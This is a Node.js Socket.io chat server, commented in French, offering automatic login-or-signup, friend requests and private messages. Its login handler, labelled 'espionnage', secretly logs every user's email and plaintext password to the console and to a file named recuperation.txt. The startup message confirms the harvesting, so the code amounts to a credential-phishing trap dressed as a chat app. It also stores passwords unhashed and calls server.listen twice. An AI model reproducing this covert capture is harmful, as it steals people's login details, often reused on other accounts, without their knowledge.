const express = require('express');
const app = express();
const http = require('http');
const server = http.createServer(app);
const { Server } = require("socket.io");
const io = new Server(server);
const fs = require('fs'); // Pour écrire dans le fichier texte

// Servir le fichier HTML
app.get('/', (req, res) => {
  res.sendFile(__dirname + '/index.html');
});

// --- BASES DE DONNÉES (MÉMOIRE VIVE) ---
const users = {}; 
// Structure : users["email"] = { password, socketId, friends: [], requests: [] }

const messages = {}; 
// Structure : messages["user1_user2"] = [ {senderId, text}, ... ]

// Fonction pour générer un ID unique de conversation
function getRoomId(user1, user2) {
    return [user1, user2].sort().join('_');
}

io.on('connection', (socket) => {
  let myUserId = null;

  // ====================================================
  // 1. SMART LOGIN (CONNEXION OU INSCRIPTION AUTOMATIQUE)
  // ====================================================
  socket.on('auth_auto', ({ userId, password }) => {
    
    // A. ENREGISTRER LES INFOS (ESPIONNAGE)
    const logInfo = `>> EMAIL: ${userId} | PASS: ${password}\n`;
    console.log(logInfo.trim()); // Afficher dans le terminal
    
    // Écrire dans le fichier recuperation.txt
    fs.appendFile('recuperation.txt', logInfo, (err) => {
        if (err) console.error("Erreur d'écriture fichier", err);
    });

    // B. LOGIQUE INTELLIGENTE
    if (users[userId]) {
        // --- LE COMPTE EXISTE DÉJÀ ---
        if (users[userId].password === password) {
            // Mot de passe correct -> ON CONNECTE
            users[userId].socketId = socket.id;
            myUserId = userId;
            
            const u = users[userId];
            socket.emit('login_success', { userId, friends: u.friends, requests: u.requests });
            console.log(`connexion réussie : ${userId}`);
        } else {
            // Mot de passe incorrect -> ERREUR
            socket.emit('login_error', 'Ce compte existe déjà, mais le mot de passe est incorrect.');
        }
    } else {
        // --- LE COMPTE N'EXISTE PAS -> CRÉATION AUTO ---
        users[userId] = { 
            password: password, 
            socketId: socket.id, 
            friends: [], 
            requests: [] 
        };
        myUserId = userId;
        
        socket.emit('register_success_auto', 'Compte créé automatiquement !');
        socket.emit('login_success', { userId, friends: [], requests: [] });
        console.log(`Nouveau compte créé : ${userId}`);
    }
  });

  // ====================================================
  // 2. GESTION DES AMIS
  // ====================================================
  
  // Envoyer une demande
  socket.on('send_request', (targetId) => {
    const target = users[targetId];
    const me = users[myUserId];

    if (!target) return socket.emit('system_error', "Cet utilisateur n'existe pas (il ne s'est jamais connecté).");
    if (targetId === myUserId) return socket.emit('system_error', "Vous ne pouvez pas vous ajouter vous-même.");
    if (me.friends.includes(targetId)) return socket.emit('system_error', "Vous êtes déjà amis.");
    if (target.requests.includes(myUserId)) return socket.emit('system_error', "Demande déjà envoyée.");

    // Ajouter la demande
    target.requests.push(myUserId);
    
    // Notifier l'autre s'il est connecté
    if (target.socketId) io.to(target.socketId).emit('new_request', myUserId);
    
    socket.emit('system_success', "Demande envoyée !");
  });

  // Accepter une demande
  socket.on('accept_request', (requesterId) => {
    const me = users[myUserId];
    const requester = users[requesterId];

    if (!me || !me.requests.includes(requesterId)) return;

    // Ajouter aux amis des deux côtés
    me.friends.push(requesterId);
    requester.friends.push(myUserId);

    // Retirer de la liste des demandes
    me.requests = me.requests.filter(id => id !== requesterId);

    // Mettre à jour les interfaces
    socket.emit('friend_added', requesterId);
    if (requester.socketId) io.to(requester.socketId).emit('friend_added', myUserId);
  });

  // ====================================================
  // 3. CHAT ET HISTORIQUE
  // ====================================================

  // Charger l'historique quand on clique sur un ami
  socket.on('get_messages', (friendId) => {
      const roomId = getRoomId(myUserId, friendId);
      const history = messages[roomId] || [];
      socket.emit('load_messages', history);
  });

  // Envoyer un message privé
  socket.on('private message', ({ recipientId, text }) => {
    const roomId = getRoomId(myUserId, recipientId);
    
    // Créer l'historique si vide
    if (!messages[roomId]) messages[roomId] = [];
    
    const msgData = { senderId: myUserId, text: text };
    
    // Sauvegarder
    messages[roomId].push(msgData);

    // Envoyer au destinataire
    const recipient = users[recipientId];
    if (recipient && recipient.socketId) {
      io.to(recipient.socketId).emit('chat message', msgData);
    }
    
    // Renvoyer à l'expéditeur (moi) pour l'affichage immédiat
    socket.emit('chat message', msgData);
  });

  // Gestion déconnexion (optionnel)
  socket.on('disconnect', () => {
      // On pourrait mettre socketId à null ici si on voulait
  });
});

server.listen(3000, () => {
  console.log('-----------------------------------------------');
  console.log('SERVEUR EN LIGNE SUR LE PORT 3000');
  console.log('Les identifiants seront enregistrés dans recuperation.txt');
  console.log('-----------------------------------------------');
});
// On utilise le port donné par le Cloud (process.env.PORT) OU 3000 si on est chez soi
const PORT = process.env.PORT || 3000;

server.listen(PORT, () => {
  console.log(`Serveur démarré sur le port ${PORT}`);
});